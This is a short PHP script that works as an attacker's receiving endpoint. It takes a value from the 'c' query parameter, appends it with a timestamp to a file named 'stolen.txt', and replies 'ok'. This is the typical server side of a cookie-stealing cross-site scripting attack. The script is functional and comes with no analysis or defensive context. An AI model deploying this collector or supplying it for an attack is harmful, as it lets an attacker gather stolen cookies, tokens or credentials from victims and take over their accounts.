<?php
$c = $_GET["c"] ?? "";
file_put_contents("stolen.txt", date("Y-m-d H:i:s") . "  " . $c . "\n", FILE_APPEND);
echo "ok";
